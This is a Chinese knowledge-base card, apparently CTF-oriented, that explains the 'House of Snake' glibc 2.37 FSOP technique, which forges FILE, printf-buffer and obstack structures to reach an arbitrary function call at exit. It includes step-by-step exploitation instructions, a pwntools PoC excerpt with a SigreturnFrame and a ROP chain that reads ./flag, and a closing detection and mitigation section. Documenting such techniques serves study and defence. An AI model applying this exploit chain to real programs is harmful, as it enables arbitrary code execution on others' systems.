---
id: binary-pwn-heap-house-of-snake-printf-buffer-as-file-obstack
title: House of Snake：glibc 2.37 新 vtable _IO_printf_buffer_as_file_jumps 的 overflow→obstack chunkfun 链，FSOP 调用任意函数
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-snake-printf-buffer-as-file-obstack
tags:
- pwn
- heap
- fsop
- glibc
- io-file
- obstack
- vtable
- setcontext
- orw
cve: []
severity: high
confidence: high
affected_versions: glibc 2.37（原文明确；该 vtable 为 2.37 新增）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1135
  verified_at: '2026-12-13T08:45:33+08:00'
  notes: 已对照原文与6张图片核对：glibc-2.37新增_IO_printf_buffer_as_file_jumps(overflow=__printf_buffer_as_file_overflow/xsputn)、commit四条断言、mode=obstack(11)、write_ptr==&ch+1、obstack_1grow→_obstack_newchunk→CALL_CHUNKFUN(chunkfun(extra_arg))链与源码一致；img04 _IO_flush_all_lockp+202 call [r14+0x18] rsi=EOF、img05 next结构mode=obstack、img06 call __printf_buffer_flush均确认；affected_versions glibc 2.37有原文标题/首段明确依据；已修正卡内next指针位置为fp+0xE0(指向fp+0xE8缓冲)
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-snake-printf-buffer-as-file-obstack/
draft: false
kb_aliases:
- House of Snake
- house_of_snake
- _IO_printf_buffer_as_file_jumps
- __printf_buffer_as_file_overflow
- __printf_buffer_flush_obstack
- obstack chunkfun 劫持
- glibc 2.37 FSOP
---

## 一句话结论

glibc 2.37 删除了 `_IO_obstack_jumps`、新增 `_IO_printf_buffer_as_file_jumps`，其中唯一可用的 `overflow` 是 `__printf_buffer_as_file_overflow`：伪造 FILE 与 `__printf_buffer` 结构，使 overflow 走到 `__printf_buffer_flush_obstack` → `obstack_1grow` → `_obstack_newchunk` → `CALL_CHUNKFUN(h)`，即可通过伪造 `obstack->chunkfun/extra_arg` 在 `exit` 的 `_IO_flush_all_lockp` 中调用任意函数（常接 `setcontext+61` 做 SROP/ORW）。

## 原理

- **vtable 变化**：glibc 2.37 不再提供 `_IO_obstack_jumps`，新增 `_IO_printf_buffer_as_file_jumps`（一个 `_IO_jump_t`，只实现 `overflow=__printf_buffer_as_file_overflow` 与 `xsputn=__printf_buffer_as_file_xsputn`，其余为 NULL）。
- **FSOP 入口**：程序 `exit()` → `__run_exit_handlers` → `_IO_flush_all_lockp`，对 `_IO_list_all` 链表上的 FILE 调用 `_IO_OVERFLOW(fp, EOF)`，即 `vtable->__overflow(fp, EOF)`。把 fake FILE 的 vtable 指向 `_IO_printf_buffer_as_file_jumps` 就能进入该函数。
- **结构体转换**：`__printf_buffer_as_file_overflow(FILE *fp, int ch)` 把 `fp` 当作 `struct __printf_buffer_as_file`：`{ FILE stream; const _IO_jump_t *vtable; struct __printf_buffer *next; }`——vtable 位于 `fp+0xD8`，`next` 指针位于 `fp+0xE0`，指向 `fp+0xE8` 处伪造的 `__printf_buffer`。
- **commit 校验**：`__printf_buffer_as_file_commit` 断言 `stream._IO_write_ptr >= next->write_ptr`、`stream._IO_write_ptr <= next->write_end`、`stream._IO_write_base == next->write_base`、`stream._IO_write_end == next->write_end`，然后写回 `next->write_ptr = stream._IO_write_ptr`；伪造时让这些指针相等/落在同一可写区间即可通过。
- **EOF 与 flush 条件**：FSOP 传入 `ch=EOF`，跳过 `putc`；随后只要 `next->mode != __printf_buffer_mode_failed` 且 `next->write_ptr == next->write_end`，就调用 `__printf_buffer_flush(next)`。
- **obstack 分支**：`__printf_buffer_flush` 按 `next->mode` 分发；令 `mode=__printf_buffer_mode_obstack(11)`，进入 `__printf_buffer_flush_obstack`。该函数检查 `base.write_ptr == &buf->ch + 1`（即 `next + 0x30 + 1`）后执行 `obstack_1grow(buf->obstack, buf->ch)`。
- **chunkfun 调用点**：`obstack_1grow` 在 `next_free + 1 > chunk_limit` 时调用 `_obstack_newchunk(h,1)`；其内部 `CALL_CHUNKFUN(h,...)` 在 `h->use_extra_arg != 0` 时调用 `h->chunkfun(h->extra_arg)`。因此伪造 `obstack` 结构：`chunkfun` 填目标函数/魔术 gadget，`extra_arg` 填参数，`use_extra_arg` 置 1，即可完成间接调用。
- **常见收尾**：`chunkfun` 选用 libc 中 `mov rdx,[rdi+8]; mov [rsp],rax; call qword ptr [rdx+0x20]` 一类 gadget，配合伪造的 `SigreturnFrame` 进入 `setcontext+61`，把栈迁移到堆上 ORW ROP；也可直接指向 one_gadget/后门。

## 触发条件

- glibc 2.37（`_IO_printf_buffer_as_file_jumps` 存在且 `_IO_obstack_jumps` 已移除；更高版本需核对是否仍适用）。
- 有可写 `_IO_list_all` 或伪造 FILE 链的原语（如 large bin attack 写堆地址），并泄露 libc 与堆地址。
- 程序走 `exit()`/从 main 返回等会触发 `_IO_flush_all_lockp` 的路径（`_exit` 不触发）。
- 能控制 fake FILE 的 vtable、`next` 指针、`__printf_buffer` 与 `obstack` 字段，且 fake 结构位于可读可写堆内存。

## 利用步骤

1. 泄露 libc 与 heap 基址，确定 `_IO_list_all`、`_IO_printf_buffer_as_file_jumps`（示例 libc 偏移 0x1d2ae0）、`setcontext+61` 与 gadget 地址。
2. 用 large bin attack 把 `_IO_list_all` 改写为指向堆上 fake FILE（示例先改到 `_IO_list_all-0x20` 再布局 fp 链）。
3. 在 fake FILE 上布置 `_IO_write_ptr/_IO_write_end/_IO_write_base` 等字段，vtable 指向 `_IO_printf_buffer_as_file_jumps`，`next` 指向 `file+0xE8` 附近的伪造 `__printf_buffer`。
4. 伪造 `__printf_buffer`：`write_base=0`、`write_ptr=write_end=<ch 地址>`、`written=0`、`mode=11`、`obstack=<fake obstack 地址>`。
5. 伪造 `__printf_buffer_obstack`/`struct obstack`：`chunkfun=<gadget>`、`freefun=0`、`extra_arg=<frame 地址>`、`use_extra_arg=1`，并让 `next_free+1 > chunk_limit` 触发 `_obstack_newchunk`。
6. 在 `extra_arg` 指向处布置 `SigreturnFrame`（如 `rip=open`、`rdi=buf`、`rsp=rop`）并在 frame 的 `0x20` 偏移写 `setcontext+61`；堆上布置 open/read/puts 的 ORW ROP 与文件名。
7. 发送退出选项触发 `exit()` → `_IO_flush_all_lockp` → overflow → flush_obstack → chunkfun → setcontext → ORW。

## PoC

```python
# 关键字段（原文 exp 摘要，偏移随目标 libc 调整）
file_addr   = heap_base + 0x6d0
payload_addr = file_addr + 0x10
frame_addr  = file_addr + 0x168
rop_addr    = frame_addr + 0xf8
buf_addr    = rop_addr + 0x60
obstack_addr = file_addr + 0x110
ch_1_addr   = obstack_addr + 8 + 1

fake_file  = p64(1) + p64(0) + p64(0)           # read_end / read_base / write_base
fake_file += p64(ch_1_addr) + p64(ch_1_addr)    # write_ptr / write_end 相等
fake_file += p64(0) + p64(0)                    # buf_base / buf_end
fake_file += p64(0) * 4                         # save_base .. markers
fake_file += p64(0) + p32(2) + p32(0)           # chain / fileno=2 / flags2
fake_file += p64(frame_addr)                    # _old_offset
fake_file += p16(1) + b"\x00" + b"\n" + p32(0)  # cur_column/vtable_offset/shortbuf/padding
fake_file += p64(libc.sym['_IO_2_1_stdout_'] + 0x1ea0)  # _lock（可写内存）
fake_file += p64(0xFFFFFFFFFFFFFFFF)            # _offset = -1
fake_file += p64(0)                             # _codecvt
fake_file += p64(file_addr + 0x10)              # _wide_data
fake_file += p64(0) * 3                         # freeres_list/freeres_buf/__pad5
fake_file += p32(0xFFFFFFFF)                    # _mode = -1
fake_file += b"\x00" * 19                       # _unused2
fake_file  = fake_file.ljust(0xD8 - 0x10, b'\x00')   # 对齐到 FILE.vtable
fake_file += p64(libc.address + 0x1d2ae0)       # vtable = _IO_printf_buffer_as_file_jumps
fake_file += p64(file_addr + 0xe8)              # next -> fake __printf_buffer
fake_file += p64(0) + p64(0) + p64(ch_1_addr)   # write_base / write_ptr 占位 / write_end
fake_file += p64(0) + p64(11)                   # written / mode=obstack
fake_file += p64(obstack_addr)                  # obstack 指针
fake_file += p64(0) * 6                         # obstack 前六个字段（含 next_free/chunk_limit=0）
fake_file += p64(next(libc.search(asm(
    'mov rdx, [rdi+0x8]; mov [rsp], rax; call qword ptr [rdx+0x20];'), executable=True)))
fake_file += p64(0)                             # freefun
fake_file += p64(frame_addr)                    # extra_arg
fake_file += p8(1)                              # use_extra_arg=1

frame = SigreturnFrame()
frame.rdi, frame.rsi, frame.rsp, frame.rip = buf_addr, 0, rop_addr, libc.sym['open']
frame = bytearray(bytes(frame))
frame[8:16] = p64(frame_addr)                   # gadget 的 [rsp] 写入点需可解析
frame[0x20:0x28] = p64(libc.sym['setcontext'] + 61)
frame = bytes(frame)

rop  = p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(buf_addr)
rop += p64(pop_rdx_pop_r12) + p64(0x100) + p64(0) + p64(libc.sym['read'])
rop += p64(pop_rdi) + p64(buf_addr) + p64(libc.sym['puts'])

payload = fake_file
payload = payload.ljust(frame_addr - payload_addr, b'\x00') + frame
payload = payload.ljust(rop_addr - payload_addr, b'\x00') + rop
payload = payload.ljust(buf_addr - payload_addr, b'\x00') + b'./flag\x00'
edit(2, payload)
io.sendafter("choice:", "5")                    # exit -> _IO_flush_all_lockp -> ...
```

## 变体与关联

- 与 House of Apple 2/3、House of Pig、`_IO_str_jumps` 链的区别：那些利用 `_IO_wfile_jumps`/`_IO_str_overflow`/`wide_data` 等结构；House of Snake 走的是 glibc 2.37 新增的 printf-buffer-as-file vtable 与 obstack 回调，需要伪造 `__printf_buffer` + `struct obstack` 两层结构。
- 变体：`chunkfun` 可直接填 one_gadget/后门，或换用其他能「以 rdi 指向受控结构再间接 call」的 gadget；`extra_arg` 可指向 ROP 链、SigreturnFrame 或参数结构。
- 变体：FSOP 写入原语可换 House of Orange/unsorted bin、large bin attack、tcache 毒化改 `_IO_list_all`。
- 边界：glibc 2.38+ 的 IO/vtable 校验与结构变化可能使该链失效；只有 `_exit` 或 `exit_group` 直接退出时不走 `_IO_flush_all_lockp`；fake 结构不在可读内存会触发段错误。

## 检测与防御

- 利用检测（CTF/防御）：检查 `_IO_list_all` 是否指向堆地址、FILE 的 vtable 是否指向 `__libc_IO_vtables` 段内合法跳表、`__printf_buffer`/`obstack` 指针是否落在可疑堆内存；在 `_IO_flush_all_lockp`、`__printf_buffer_flush_obstack` 与 `chunkfun` 调用点下断。
- 缓解：升级 glibc 并确认 `_IO_printf_buffer_as_file_jumps` 相关结构是否有额外校验；启用 Full RELRO、safe-linking、CET/CFI；减少对大 bin 写入与 `_IO_list_all` 可写面的依赖。
- 程序侧：最终退出前对 `_IO_list_all` 链与 vtable 做完整性检查；避免在不可信堆布局下调用 `exit` 刷新。
